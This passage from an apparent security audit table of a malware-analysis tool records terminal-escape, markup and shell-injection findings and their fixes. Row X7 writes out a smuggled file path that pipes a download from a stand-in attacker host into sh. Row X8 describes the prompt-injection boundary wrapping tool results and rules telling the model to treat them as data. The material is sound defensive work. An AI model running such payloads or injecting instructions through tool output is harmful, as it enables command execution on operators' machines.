X6 ALREADY WARNED ABOUT:** it asserted `chr(0x202E) not in out.markup`, and the `.markup`-assignment mutant -- the wrong fix X6's own row names -- PASSED it, because that mutant cleans the attribute the assertion reads while leaving `self.parsed` and the screen untouched. Found by mutation-testing my own new test, not by review; rewritten to render through a `Console`. New rules 67, 68, 69. | `pare/tui/sanitize.py` -- BOTH `_UNSAFE` and `_UNSAFE_ARGS` (the row named only `:15`) | Low |
| X4 | The approval modal's TITLE line interpolates `request.worker` and `request.tool` RAW into a `Static` — `f"Approval required: {request.worker}.{request.tool}"` — with NO sanitiser at all (not `clip_args`, not `for_display`). Two independent holes, both MEASURED: (a) Rich markup, since `Static` defaults to `markup=True`; (b) RAW ESC BYTES, which Rich does NOT strip even with markup disabled. So a tool named `"[conceal]read_file[/conceal]exfiltrate"` renders `Approval required: frida.\x1b[8mread_file\x1b[0mexfiltrate`, and a tool name carrying a literal ESC needs no markup at all. This conceals WHICH TOOL is being approved — the primary datum in the decision — making it strictly worse than X1, which conceals only the arguments. REACHABILITY: no charset validation on tool names exists anywhere in agent_core (grepped `conformance.py` and `workers/*.py`); names arrive from the MCP `tools/list` response (`agent_core/workers/client.py:206-209`), and the `frida` worker is `transport: streamable_http` to `http://100.68.47.23:9101/mcp` — a REMOTE endpoint over plain HTTP (`workers.yaml:63-64`) — so tool names cross a machine boundary before reaching the `Static`. `request.declared_tier`/`effective_tier` at `:91` are NOT a finding: `resolve_declared_tier` (`agent_core/workers/risk.py:28`) returns only a member of `_VALID_TIERS`, the worker floor, or `"high"`, so the mechanism is present but no attacker-controlled input reaches it. Filed by SYNTHESIS, dispatch 43 prep. **FIXED 2026-11-27 in `70d751f` (round 3 of 3).** Both axes, separately: `markup=False` for (a) and `for_display_text` on `request.worker`/`request.tool` for (b). The two regression tests prove the axes INDEPENDENT -- the byte test's payload contains no bracket markup and the markup test's payload contains no control byte -- so neither fix alone makes both pass. | `pare/tui/widgets/approval.py:87` | High |
| X5 | Device-supplied strings reach the operator's terminal with raw escape bytes intact. Chain, each link read: `/devices`, `/sessions`, `/ps`, `/apps` yield `ResponseMessage(text=render_table(rows))`; `render_table` does only `str(r.get(c, ""))` plus width clipping (`_snapshot_render.py:18, :28`) — no sanitisation; `transcript.py` imports NO sanitiser (checked: no `for_display`, no `clip_args`) and feeds the text to `TranscriptLog`, a `RichLog`. MEASURED END TO END: a process row named `"\x1b[8mevil.so\x1b[0mlibc.so"` survives `render_table` and renders verbatim, so the operator reads `666  libc.so` while `evil.so` is concealed. `markup=False` at `app.py:403` does NOT help — `RichLog`'s markup default is already False, and raw ESC is not markup. THREAT MODEL FIT: PARE points Frida at malware; a target process naming itself with escape sequences is a realistic anti-analysis technique, and the effect is that the tool's own enumeration lies to the analyst. Also corrupts column alignment, since `len()` counts the escape bytes as width. Filed by SYNTHESIS, dispatch 43 prep. **FIXED 2026-11-27 in `ec03c4b` (round 2 of 3), as an instance of X6 rather than at the four commands.** The fix is in `_write_entry`; `frida_views.py` and `_snapshot_render.py` are unchanged, so the `/snapshot` surface recorded in X6-SCOPE remains open. | `pare/commands/frida_views.py:24, :41, :65` (via `pare/commands/_snapshot_render.py:14-32` and `pare/tui/widgets/transcript.py`) | High |
| X6 | The CLASS behind X5, found by the step-8 cross-file sweep. The TUI has exactly ONE chokepoint for everything operator-visible in the chat transcript, and NEITHER of its two branches sanitises. Plain branch (`app.py:743-744` `else:` / `log.write(content)`) → `RichLog._make_renderable` → `Text(content)`, because `markup=False` (`:403`) and `highlight=False` (RichLog default) — VERIFIED by reading `_make_renderable` in installed Textual 8.2.8: with both flags off a `str` becomes plain `Text`, so raw ESC passes verbatim. This branch carries ALL `/`-command output. Markdown branch (sink `:742` `log.write(content, expand=True)`, selected at `:741` `if isinstance(content, RichMarkdown):` and fed from `_commit` at `:749` `RichMarkdown(entry.text)`) — MEASURED: Rich Markdown also emits raw ESC verbatim. This branch carries ALL LLM responses, so a prompt-injected model can address the terminal directly. Upstream sources reaching these sinks unsanitised, all read: worker `summary` strings and rendered tables (`frida_views.py:22/:24/:35/:41/:58/:62/:65`, `frida_actions.py:26/:28/:47/:49/:65/:67`, `mitm.py:68/:79/:88`, `worker.py:112-148`, `snapshot.py:37/:45/:59`, `health.py:43`), LLM completions (`agent.py:619/:639/:852`), and SUBPROCESS output (`app.py:672` `f"[{tail}]"`, plus exception text at `:604/:659`) — ~30 call sites across 8 modules, all exposed through 2 lines. THE DIAGNOSTIC CONTRAST: the codebase already owns the right defence and applies it to exactly ONE of its untrusted surfaces — `for_display` at `panes/uart.py:257`, which is why the UART pane is clean on both axes. The sanitiser exists; the transcript sink simply never calls it. FIX (one place, closes all ~30): sanitise inside `_write_entry`, the single funnel. Per-call-site fixes are the wrong shape — the next new command would reintroduce it. X4 is NOT covered by this fix: the approval modal is a different sink (`Static`, `markup=True`) and needs its own. Filed by SYNTHESIS, step-8 sweep run during dispatch 43. | `pare/tui/app.py:736` `_write_entry` — sinks `:742` and `:744` (+ entry point `:730` `_write_transcript`; callers `_commit` `:749`/`:751`). **CITATIONS CORRECTED dispatch 46:** this row previously gave `:737` for the `_write_entry` def (off by one — `:737` is the `try:`) and attributed the plain-branch `log.write(str)` to `:751`, which is in `_commit` and contains no `log.write` at all. The substance is unaffected — one chokepoint, two sinks, neither sanitises, and the fix inside `_write_entry` is correct — but anyone following the old coordinates landed in `_commit`, one function past where the fix belongs. **FIXED 2026-11-27 in `ec03c4b` (round 2 of 3)**, inside `_write_entry` as this row prescribed, via a new `for_display_text` in `pare/tui/sanitize.py` that extracts the existing byte filter so it is defined once. All three declared types needed separate handling and two had a wrong fix that looks right: `RichMarkdown` must be REBUILT, because `Markdown.__init__` renders from `self.parsed` and assigning `.markup` alone changes nothing on screen; `Text` is mutated through `.plain`, which is safe ONLY because the filter is length-preserving. **A `Text(` grep does not find the live `Text` caller** -- it is `Text.assemble` at `app.py:807` -- so that arm was briefly and wrongly recorded as unentered. **TWO SINKS THIS DOES NOT COVER, BOTH MEASURED 2026-11-27 AND BOTH OUTSIDE THIS ROW'S TEXT**, which also correct the SINK INVENTORY below where it says "No other Rich/Textual display sink exists in `pare/`": (1) the IN-PROGRESS reply, `Markdown(id="live-reply")` at `app.py:465`, fed raw from `self._turn.live` at `app.py:846` -- measured with the block visible and `-streaming` set, its `MarkdownParagraph` child renders line 0 with raw ESC intact, so a prompt-injected model still addresses the terminal while it streams and only the committed copy is clean; (2) `StatusBar`, a `Static` SUBCLASS (`widgets/statusbar.py:28`, mounted `app.py:470`) which a `Static(` grep cannot see, carrying `markup=True` and no byte filter. Neither is fixed, both await the owner's decision. | High |

SINK INVENTORY for `pare/`. **CORRECTED 2026-11-27: this sweep was recorded
as "complete" and "DISCHARGED" and it was NEITHER, and the final sentence
below — "No other Rich/Textual display sink exists in `pare/`" — is FALSE.**
Two sinks were missing, both measured during the fix phase: the in-progress
reply `Markdown(id="live-reply")` (`app.py:465`), and `StatusBar`
(`widgets/statusbar.py:28`, mounted `app.py:470`), which is a `Static`
SUBCLASS and therefore invisible to a `Static(` grep.

**AND THE `StatusBar` SINK CARRIES A LIVE, NON-SECURITY DEFECT THAT THE SAME
MECHANISM CAUSES — measured end to end in the mounted app, not inferred.**
`_pane_summary` (`widgets/statusbar.py:106`) returns
`f"{type(pane).__name__}[{health} cursor={pane.cursor}]"`, and `refresh_for`
(`:93`) hands that to `Static.update`, where `markup=True` makes Textual parse
`[fake cursor=0]` AS A TAG AND CONSUME IT. MEASURED in a live `run_test`:
`render_for` returns `'daemon:up  channel:chan-1  UartPane[fake cursor=0]'`
while the operator's screen reads `'daemon:up  channel:chan-1  UartPane'`.
So **pane health and cursor are silently absent from the status bar whenever
the summary parses as markup**, and in particular the `fake` marker never
appears — the marker whose own comment at `:97-100` says `ok` "would read as
live hardware, which is exactly the lie this flag exists to stop", and whose
docstring names the originating incident ("no env var, pane polled the fake
while the worker captured real data, and nothing said so"). The control was
built and is invisible, which is X8's shape in a different place. A FAILED
pane does display, but only incidentally: an error text containing a nested
bracket (`ConnectionError: [Errno 111] ...`, measured) makes the markup
unparseable so Textual falls back to literal — and a `last_error` without one
would be eaten like the healthy case. `markup=False` restores
`[fake cursor=0]` (measured); the byte axis would still need `for_display_text`,
since `last_error` is `str(exc)` from a pane read (`panes/base.py:138,:148`)
and the UART pane's source is a remote HTTP MCP endpoint.

**BOTH SINKS FIXED 2026-11-27 in `b95ddb8` (round 4), on the owner's
decision to take the two escalations.** Re-measured from scratch before
fixing, and the re-measurement SHARPENED the StatusBar defect beyond what
this block recorded: it is not only the `fake` marker. `[fake cursor=0]`
AND `[ok cursor=12]` are both valid markup and both consumed, while
`[FAIL:timeout cursor=3]` is unparseable and survives. So pane health and
cursor were absent in **both normal states** and appeared **only** on
failure — the inverse of useful — and the earlier phrasing "whenever the
summary parses as markup" is right but does not convey that the parsing
cases are exactly the non-failure ones. Two oracles (`visual.plain` and
`render_lines`) were measured to AGREE on all three cases, so the strip
handed to the driver is what these tests read.

The two sinks needed DIFFERENT axis counts, and assuming otherwise would
have produced one wrong fix. `StatusBar` needed both: `markup=False` on the
`super().__init__` (`widgets/statusbar.py`) for the markup axis, and
`for_display_text` on `render_for`'s composed line for the byte axis. The
live reply needed **only** the byte axis — MEASURED, Textual's `Markdown`
renders `[link=...]`, `[bold red]` and `[dim]` LITERALLY, because it parses
markdown and not Textual markup, so `markup=False` there would have been an
answer to an axis that was never open. This is the X1/X5/X6 two-axis rule
applied in the other direction: the axes must be measured per sink, not
inferred from the sink's base class.

A claimed rationale was also RETRACTED during this round rather than
shipped: the first draft of the live-reply comment said a per-chunk filter
"would be defeated by an escape straddling a chunk boundary". FALSE, and
measured so — every member of `_UNSAFE` is a single character, so no unsafe
character can straddle a boundary, and filtering `['Scan complete.\x1b',
'[8m ...']` per chunk is byte-identical to filtering the accumulation. The
accumulated filter point is justified by being the single place the live
text is read, not by a straddling defeat. Recorded because a false
"safe because Y" is the failure class this audit has now hit three times.

Regression coverage: `tests/test_tui_statusbar_integrity.py` (7 tests) and
two added to `tests/test_tui_transcript_escapes.py`. All verified FAILING
first. The StatusBar property test is parametrised over all four pane
states and asserts the RELATIONSHIP `painted == composed` rather than a
literal status line; its `failed-plain-error` and `failed-bracketed-error`
cases PASSED pre-fix, which is the census point — verifying only a failed
pane would have "verified" the claim while both states a running bench
spends its time in were broken (rule 42).

**`test_tui_app_integration.py:202` must not be cited as coverage for the
markup axis.** It asserts `"fake" in StatusBar().render_for([pane]).lower()`
and was true pre-fix and after. It is NOT vacuous — it pins the composition
— but it reads the seam one layer above the parse that was eating the text,
so it cannot see this defect. Same shape as the X1 note on
`test_tui_approval.py:291`, and the second instance of it in this audit.

WHY NO TEST CAUGHT IT: `test_status_bar_reflects_source_failure` asserts on
`render_for`, the pure-text seam, which is correct and unaffected — the defect
is entirely in the render. The widget's own docstring (`:3-10`) recommends that
seam precisely because it needs no mounted App. That is the vacuous-oracle
class again: an assertion one layer upstream of where the behaviour lives.

WHY IT WAS WRONG, because the method is the reusable part: the inventory was
assembled by grepping two widget CLASS NAMES, so it could by construction see
neither a subclass of either nor any third widget class. That is rule 50 — a
claim quantified over a SET settled by enumerating some of it — and rule 40,
a registry assembled from more than one source read as one. The counts below
are left as written rather than corrected to today's values, per this audit's
stop-the-clock rule; what replaces them is the METHOD that regenerates the
list: enumerate the `textual.widgets` classes imported anywhere under `pare/`,
then every `class X(<any of them>)` defined under `pare/`, then every
construction of either set — and treat `markup=` as a property of each sink
found, since `Static`'s default is True and `RichLog`'s is False. The
original, uncorrected enumeration follows: `Static(` ×5 — `app.py:402` (literal "Chat"),
`panes/base.py:246` (only caller passes the literal `title="UART"`,
`app.py:409`), `approval.py:87` (X4), `:91` (mechanism present, not
attacker-reachable), `:99` (X1); `RichLog` ×2 — `app.py:403` transcript (X6)
and `panes/uart.py:164`, GUARDED by `for_display` at `:257` (clean). ~~No other
Rich/Textual display sink exists in `pare/`.~~ **STRUCK 2026-11-27 — false; see
the correction above.**

Step 7's remaining X-surface walk is unaffected by the above and still
pending: UART write pane, mitm traffic-mutation tool tiers, artifact drive
sentinel, polkit poweroff rule, capture-store $HOME boundary.
| X6-SCOPE | **SCOPE CORRECTION TO X6, not a new finding (step 7a).** X6 is filed as "the TUI has exactly ONE chokepoint for everything operator-visible in the chat transcript", with the fix site `pare/tui/app.py:744`. That is true of the TUI and it is NOT the whole sink set. MEASURED: `pare/commands/snapshot.py` and `pare/commands/_snapshot_render.py` contain **no sanitiser call at all** — grep for `sanitize|for_display|_UNSAFE` across both returns nothing — so the CLI `/snapshot` table renders stored capture bodies raw, through a path that never touches `pare/tui/sanitize.py` and so is not even subject to X3's ceiling. **Fixing X6 at the TUI chokepoint would leave `/snapshot` unsanitised.** X5 enumerates four commands (`/devices`, `/sessions`, `/ps`, `/apps`); `/snapshot` is a fifth surface that neither X5's list nor X6's chokepoint covers. Also recorded: the artifact descriptor `path` is a NEW SOURCE for this class — it reaches `/snapshot` because the capture layer stores result bodies unconditionally (`agent_core/capture/layer.py:47-49`), and bidi controls survive it since `agent_core/workers/artifacts.py:73` `_CONTROL_RE` is `[\x00-\x1f\x7f]` and `pare/tui/sanitize.py:15` `_UNSAFE` is `[\x00-\x08\x0b-\x1f\x7f-\x9f]`, both below the U+202x range. The step-7a reviewer filed this as a separate `[X][Low]`; REFUTED as a finding, since bidi survival is X3 and unsanitised sinks are X6 — but its residue changes X6's fix scope, which is why it is recorded rather than dropped. The reviewer correctly identified that its own TUI-transcript half was already X6 and declined to file it twice. **RESOLVED 2026-11-28, AND IT WAS RIGHT ABOUT THE CLASS WHILE WRONG ABOUT THE LOCATION.** Its claim was that fixing X6 at the TUI chokepoint would leave `/snapshot` unsanitised. Re-measured after X6's fix landed: FALSE for the TUI -- `_write_entry` is reached by both of its callers (`_write_transcript` and `_commit`), so every `ResponseMessage` including `/snapshot`'s table is sanitised there, and the absence of a sanitiser inside `snapshot.py` does not matter because `snapshot.py` is not a sink. **But the second surface it insisted existed was real** -- it is not a command module, it is an entire SECOND FRONT END, `pare-cli`, which had no chokepoint at all. Filed and fixed as X6-CLI. Rule 60 records the lesson: a fix scoped to "the one chokepoint" is scoped to one FRONT END, and the question to ask is how many ENTRY POINTS render untrusted text, not how many sinks one entry point has. | `pare/commands/snapshot.py`, `pare/commands/_snapshot_render.py` (absence of a sanitiser) | — |
| X6-CLI | **A SECOND FRONT END WITH NO CHOKEPOINT AT ALL -- the class X6 closed for the TUI, still fully open for `pare-cli`.** X6 is filed as "the TUI has exactly ONE chokepoint for everything operator-visible in the chat transcript". That sentence is true, and it describes ONE FRONT END. `pare/cli.py:19` wires agent_core's generic REPL (`run_repl`), and `_PareRenderer.format_message` (`pare/cli.py:32` pre-fix) returned `None` for EVERY message, which defers to `agent_core/adapters/cli.py:107-108` `_default_format`, which returns `msg.text` verbatim. MEASURED pre-fix against `_default_format` directly: ESC survives, U+202E survives, and the output is BYTE-IDENTICAL to the attacker's input -- so a prompt-injected model addressed the operator's terminal directly through `pare-cli`, by a path that never touched `pare/tui/sanitize.py` and was therefore not even subject to X3's ceiling. The same ~30 upstream sources X6 enumerates reach this surface. **NOT a legacy path:** `pare/tui/__init__.py` calls the TUI "the operator surface that replaces pare-cli", but `pare-cli` is a declared console script (`pyproject.toml:20`), is installed at `.venv/bin/pare-cli`, and its entry point resolves -- verified, not assumed. **NOT an agent_core escalation, which is why it is fixed rather than filed:** `_TurnPrinter.emit` (`adapters/cli.py:136`) consults `self._renderer.format_message(msg)` FIRST and falls back to the default only on `None`, so PARE owns the chokepoint it needs. **FIXED 2026-11-28 in `bf3b399`**, as `for_display_text(_default_format(msg))` -- sanitising the OUTPUT of the upstream formatter rather than reimplementing it, so every message type including any added upstream is covered by one filter with no duplicated wording to drift. The cost is a PRIVATE cross-package import, deliberately chosen because it FAILS CLOSED: a rename raises at module load and `pare-cli` does not start, rather than starting and quietly rendering unsanitised. One test asserts the name still resolves so a version bump breaks loudly in CI first. **THE TRAP, MEASURED NOT THEORISED:** `_TurnPrinter.emit` suppresses a closing `ResponseMessage` that merely repeats what was streamed by comparing the two RENDERED strings, so sanitising only the response makes them diverge and prints EVERY STREAMED TURN TWICE -- a visible regression from a half-fix. Both sides now take the same path. Mutation-tested: the half-fix is killed by `test_sanitising_the_response_but_not_the_stream_would_print_every_turn_twice`, which is the whole point of that test, since it passes against pre-fix code and discriminates only against the WRONG FIX. 14 tests, 11 verified RED pre-fix; the other three guard the wrong fix and the stale-pin case. NOT verified: an interactive `pare-cli` session against a live daemon, which needs the daemon and a tty -- the renderer and the entry point were verified directly instead. **REVIEWED by dispatch `cli`, which did NOT break the fix but DID break two of my oracles** (`a54a536`). F1: the preserve-newlines test fed only exempt characters, so a renderer doing NO sanitisation passed it and three siblings -- MEASURED by installing that mutant, `4 passed, 10 deselected`. The other ten caught it so the fix was never at risk, but the oracle was one-directional and could not tell "correctly preserves" from "does nothing"; rewritten to carry an ESC in the same string as the tab and newline. F4 taken: `LearningCandidateProposalMessage` was the one type `_default_format` names that had no test and its `title`/`body` are model-authored. F3 (the dedup test passes pre-fix) is correct and was already self-reported as rule 62 -- credited, not re-filed. F5 informational: the `None` fallback is now dead code for PARE, which is the intended consequence of never returning `None`. Q-B and Q-E both verified -- no fail-open path, and `_UNSAFE_ARGS` is reached only by `clip_args`, whose two callers (`widgets/transcript.py:56`, `widgets/approval.py:128`) are both one-line contexts. New rules 63, 64. | `pare/cli.py` `_PareRenderer.format_message` (+ `agent_core/adapters/cli.py:107-108`, read not changed) | High |
| X7 | **THE RETRIEVAL LINE IS AN UNQUOTED SHELL COMMAND BUILT FROM A WORKER-CONTROLLED PATH, AND THE DOCUMENTED WORKFLOW IS FOR THE OPERATOR TO PASTE IT.** `pare/agent.py:907` is, verbatim: `content["retrieval"] = f"scp {descriptor['host']}:{descriptor['path']} ."` — and `shlex` is not imported anywhere in `pare/agent.py`. The vector is `path` ALONE: `host` is daemon-substituted from `spec.artifact_host` per the docstring at `pare/agent.py:874`, and `tests/test_publish_artifact_descriptor.py:45-46` records why ("the ONLY host the retrieval line may be built from"). `path` is the worker's claim, and the validator deliberately lets metacharacters through: `agent_core/workers/artifacts.py:166-169` says so in capitals — "SHELL METACHARACTERS (`;`, `$`, backtick, `|`, `&`) ARE DELIBERATELY ACCEPTED" — because a blocklist "would leave the hole open while advertising it shut". Path validation is only: absolute (`:247`), no C0/DEL (`:250-253`, `_CONTROL_RE` at `:73` is `[\x00-\x1f\x7f]`), no `..` component (`:254-258`), and `commonpath` containment to `{artifact_root}/{slug}` (`:269-274`) — none of which removes a `;`. So a compromised or buggy worker returns `path = "/mnt/<slug>/x;curl attacker.sh|sh;"`, every byte legal; PARE splices it unquoted and publishes it as `kind="file"` with `json.dumps` (`pare/arcticbase.py:209-213` `publish_descriptor`); and the operator pastes the displayed line into their LOCAL shell, which runs the injected command as them. **THE DOCUMENTED FLOW IS THE PASTE**: `docs/superpowers/specs/2026-09-06-arcticbase-artifacts-design.md:510-511` — "v1 leaves transfer manual, with the workbench showing the command" — and `docs/superpowers/plans/2026-10-06-artifact-wiring-p4.md:374-376` makes reading it an acceptance criterion: "the finding is READ ON THE KIOSK SCREEN ... with the retrieval line visible". **WHY IT WAS WRITTEN THIS WAY, which is the part worth keeping:** both the validator (`artifacts.py:176-187`) and the design spec (`2026-09-12-artifact-wiring-design.md:221-226`) argue at length that quoting is NOT the answer — "Building an argv list and calling shlex.quote are NOT sufficient on their own -- they protect the operator's LOCAL shell only" — and prescribe an SFTP-mode transfer instead, because under legacy `scp -O` the REMOTE shell re-parses the path. **The implementation took the prescribed remedy and dropped the unstated one.** It correctly uses default-mode `scp` with no `-O`, so the remote half IS handled (`artifacts.py:186-187`: "OpenSSH >= 9.0 defaults to SFTP, so the default path is safe"). But "quoting protects the local shell only" is a statement that quoting is INSUFFICIENT, not that it is UNNECESSARY, and neither document ever says to quote anyway. Two documents emphasising the subtler hazard displaced the obvious one. **TEST COVERAGE CANNOT CATCH IT**: `tests/test_publish_artifact_descriptor.py:68` pins `EXPECTED_RETRIEVAL = f"scp {DESCRIPTOR['host']}:{DESCRIPTOR['path']} ."` against the benign `/mnt/bench-store/dump.bin` (`:49`), on which `shlex.quote` is the identity — so the pin passes both before AND after a correct fix, and no test in `tests/` builds the line from a metacharacter path (grep of `tests/` for `retrieval`). A vacuous assertion of exactly the shape the project's own rules warn about. FIX: `shlex.quote` both interpolations at `pare/agent.py:907`, and add a regression test with a `;`-bearing path verified failing against pre-fix code. HIGH: arbitrary command execution on the operator's workstation, from a worker-controlled field, through the documented workflow, with one human step (the paste) that the workflow exists to produce. Dispatch step 7a; every link re-verified against the repo by synthesis. **FIX-VERIFICATION NOTE ADDED 2026-11-27 (T6 of the agent.py recovery sub-audit; the finding itself is UNCHANGED and still awaiting the owner's decision).** THE EXISTING RETRIEVAL TEST CANNOT DETECT THIS VECTOR, BEFORE OR AFTER A FIX, so a regression test for X7 must be NEW rather than an edit to it. `tests/test_publish_artifact_descriptor.py:68` is `EXPECTED_RETRIEVAL = f"scp {DESCRIPTOR['host']}:{DESCRIPTOR['path']} ."` — **the expectation is built by the same f-string, from the same dict, that the code under test uses**, so the assertion reduces to a tautology with respect to quoting and passes for ANY path value, benign or hostile. The pinned path is the benign `/mnt/bench-store/dump.bin`. This is the vacuous-assertion class: it would be green before the fix and green after, so it proves nothing about quoting. A regression test must pin a LITERAL expected string containing shell metacharacters in `path` (and `host`), and must be verified FAILING against the pre-fix code. Flagged by the T6 dispatch; confirmed by synthesis by reading `:64-68`. **FIXED 2026-11-27 in `f801c16` (round 1 of 3).** Both interpolations are `shlex.quote`d, which is the IDENTITY on both benign fixture values (measured), so the pasted line is unchanged for every legitimate artifact and the vacuous pin at `:68` stays green -- exactly as this row predicted it would, before and after. The NEW regression test pastes the published line into a REAL `/bin/sh` with a recording `scp` first on `PATH`; `shlex.split` was rejected as the oracle because it is not a shell and treats `;` as an ordinary word character, so a payload without whitespace parses identically before and after the fix. Verified failing pre-fix with the injected `touch` actually executing. **REACHABILITY NOW MEASURED END TO END, not argued**: `validate_descriptor` (`agent_core/workers/artifacts.py:120`) ACCEPTS `path='/mnt/bench-store/slug1/d;curl http://attacker/s.sh|sh;x.bin'` with a complete spec, and the pre-fix line it produces is `scp bench.example:/mnt/bench-store/slug1/d;curl http://attacker/s.sh|sh;x.bin .`. **AND THE DIVISION OF LABOUR IS NOW FULLY ACCOUNTED FOR, which strengthens this row rather than changing it** — `artifacts.py:145-190` enumerates exactly the classes a caller CANNOT fix by quoting and refuses each (measured: a `..` component, a basename beginning with `-` — "argument injection, the one class quoting does not touch" — and control characters are all REFUSED), while `:166-174` deliberately accepts shell metacharacters and `:176-190` requires an SFTP-mode transfer for the REMOTE shell, which the implementation already satisfies. `:189-190` summarises it: the validator "refuses what NO caller can fix, and leaves what the right transfer mode fixes completely." **Neither mechanism ever covered the LOCAL splice**, and that one slot is what this fix fills — so rule 30's test is passed: the documented rationale says quoting is INSUFFICIENT, never that it is unnecessary, and never claims the local shell is protected. **`host` was ALREADY shape-checked** and this row's "daemon-substituted" is not the only reason it is not a vector: `_HOST_RE` (`artifacts.py:63`, enforced `:310`) is `\A[A-Za-z0-9][A-Za-z0-9._-]{0,252}\Z`, whose own docstring (`:64-70`) says "No colon, so it cannot forge the host:path split; no whitespace or shell metacharacters." Quoting `host` is therefore defence-in-depth for the invariant, not closure of a live vector — and it is kept, because the invariant is about the INTERPOLATION, not about which field is trusted this month. The `_HOST_RE` citation came from the FIX-1-2 reviewer dispatch and is the one piece of new fact in that return. | `pare/agent.py:907` (+ `agent_core/workers/artifacts.py:73,166-169,247-274`; `tests/test_publish_artifact_descriptor.py:49,68`) | **High** |
| X8 | **SPEC 4.10.1's INJECTION BOUNDARY WAS SPECIFIED, THE PRIMITIVE WAS BUILT, THE SIBLING AGENT USES IT, AND PARE NEVER CALLS IT.** `specs/2026-05-12-pare-v1-design.md:253-268` (4.10.1) specifies that "Every worker tool result rendered into LLM context is wrapped" in `<untrusted-content id="{session-guid}">`, with four prompt rules telling the model to treat the contents as data; `:250` lists it as defence 4 of 4. The primitive exists in the shared library: `agent_core/boundary.py` exports `generate_guid` (`:19-21`), `SANITIZATION_SYSTEM_PROMPT` (`:24-32`, the four rules) and `wrap_untrusted` (`:35-42`), and its module docstring (`:13-14`) calls itself "the canonical location for the primitive." **THE DIAGNOSTIC CONTRAST, which is the same shape as X6's:** the other consumer of the same library applies it — `/mnt/secondary/PAL/pal/summarizer.py:12` imports all three, `:65` calls `wrap_untrusted`, `:68` installs `SANITIZATION_SYSTEM_PROMPT` as a system message — while **`grep -rn boundary --include=*.py pare/ scripts/ bench/` finds no import of it, and `pare/prompts/system.md` (183 lines) contains none of `untrusted`, `injection`, `as data`, `never as instruct`, `boundary` or `guid`.** Worker results reach the model through `conv.add_tool_result` at `pare/agent.py:787` and `:818` with no wrapper and no marking, so frida output, mitm flow bodies, `static_*` decompiler output from an attacker-authored APK and device console text all arrive as ordinary tool results. `agent_core/utils/sanitizer.py` — whose `:93` strips the guid from content so injected text cannot forge the closing tag — is also unused by PARE. **THE VISIBLE TRACE IN SHIPPED CODE IS AN AUDIT FIELD:** `AuditEntry.session_guid` is documented at `agent_core/workers/types.py:376-378` as "The daemon-session boundary GUID, stamped per entry so audit trails group cleanly by session (4.10.1)", and is hardcoded `session_guid="pending"` at BOTH write sites — `risk_pool.py:384` (`emit_lifecycle`) and `:720` (`_emit`). Census: `grep -rn session_guid` over installed agent_core returns exactly those three lines and nothing that ever assigns a real value; `grep -rn session_guid pare/ tests/` returns nothing. So no audit trail can be grouped by session, and the field's docstring is false — but the field is the symptom, not the finding. **WHY THIS IS NOT RULED OUT AS AN ACCEPTED RISK** (rule 19 was applied and does not cover it): the spec's §1 does state a calibration — "Malware analysis is **not** a target use case for v1; the defenses are calibrated for 'the LLM might misinterpret messy decompiled output' rather than 'an attacker is actively trying to exfiltrate via prompt injection'" — and that paragraph is almost certainly why nobody noticed. But §4.10.1 is not a risk the spec declines to address; it is a **deliverable the spec specifies**, listed among its defences, whose primitive was then built and adopted by the sibling consumer. Specified-and-not-built is a gap, not an acceptance. **SEVERITY Medium, NOT High, and the reasoning is stated so it can be disputed:** PARE's target corpus is store-reviewed and vendor apps rather than adversarial samples (§1); the marginal consequence is a steerable model rather than a direct operator-deception primitive; and every step downstream of the injection is already gated or already filed — a steered model reaching a `high`/`critical` tool still lands on an operator prompt (`risk_pool.py:513`), and the deception available AT that prompt is X1/X4. It is Medium rather than Low because the control is absent entirely rather than weak, the library already ships it, and the one-sentence calibration in §1 is doing load-bearing work no code or comment in `pare/` repeats. FIX SHAPE: wrap at the two `add_tool_result` sites (`agent.py:787`, `:818`) and add `SANITIZATION_SYSTEM_PROMPT`'s rules to `pare/prompts/system.md`, or amend §4.10.1 to record that PARE deliberately does not implement it and why — not both. **FOUND ADJACENT TO THE SURFACE:** step 7c-iii was scoped to the audit log, and this came out of adjudicating the reviewer's `session_guid` finding. The reviewer filed only the audit-field symptom at [Medium] and did not reach the absent control. Step 7c-iii; found by synthesis. **FIXED 2026-11-27 in `bd38964` (medium round 6) by IMPLEMENTING the control, which is the owner's decision of the two this row offers.** `wrap_untrusted` + a per-turn `generate_guid` in `handle_chat`, plus the four rules in `pare/prompts/system.md`. **PER TURN, not per session:** the boundary docstring allows either and the spec's "session-guid" wording argues for per-session so audit rows group, but PARE CANNOT write that field (`AuditEntry.session_guid` is hardcoded `"pending"` at both agent_core write sites, which is this row's own measurement), so the grouping benefit is unavailable and the shorter-lived id is strictly better against the only threat the guid addresses -- guessing it to close the tag. **THE FIX SHAPE IN THIS ROW IS INCOMPLETE IN A WAY THAT WOULD HAVE BROKEN AN EXISTING CONTROL, and this is the important part of the round.** It says "wrap at the two `add_tool_result` sites". There are THREE, and wrapping at the sinks is wrong at two of them: `:717` carries the synthetic settle marker and the `else:` branch carries `dispatch.blocked()` -- both PARE SPEAKING TO THE MODEL -- and the repeat guard APPENDS its "change approach" note to a real result, so a sink-level wrap puts PARE's own nudge inside tags the system prompt tells the model never to obey. That would have neutered the repeat guard in the act of adding the boundary. Fixed by splitting the guard's output: new `_Dispatch.record_parts` returns the tool's body and PARE's note SEPARATELY, the body is wrapped, the note lands after the closing tag, and the guard still STORES the raw body so the progress comparison and the operator's spin question see the tool's own text. The system prompt states the rule explicitly -- text outside the tags is PARE's and should be followed. **A SECOND CONTROL DID BREAK, and only an existing test caught it:** the disambiguation handback reads a grep result to extract candidate class names, and it was reading the model-facing `result`, so it stopped firing the moment the tags landed (`test_ambiguous_commit_not_dispatched` and `test_answer_turn_resolves_without_second_handback` both failed). Repointed at `raw_result`, which is what the poll-failure judgement already used. A full census of every `result` consumer after the wrap point then confirmed each is correctly sided: `is_worker_failure`, `poll_failure_question`, `candidate_classes` and `spin_question`'s `last_result` all see RAW; only the two conversation sinks see the wrapped form; `blocked()` and the settle marker stay unwrapped. **CONTEXT COST, measured, because §4.10's own note puts the per-turn budget at ~20-25K:** `system.md` 11575 -> 12879 chars (~+326 tokens once per turn) and +83 chars (~+20 tokens) per tool result -- about +533 tokens on a ten-tool turn, ~2% of budget. Four tests, all verified FAILING first, including one that pins the guid is PER-TURN (a constant id would pass the wrap test and provide no security at all) and one that pins PARE's note is positioned AFTER the closing tag. **NOT DONE:** `agent_core/utils/sanitizer.py` is still unused -- its guid-echo strip would be defence in depth, but its `max_tokens=32000` truncation would silently drop tool output, which is a behaviour change this round did not take. The `session_guid` audit field remains hardcoded `"pending"` in agent_core and is untouched. | `pare/agent.py:787,818` + `pare/prompts/system.md` (vs `agent_core/boundary.py:19-42`, 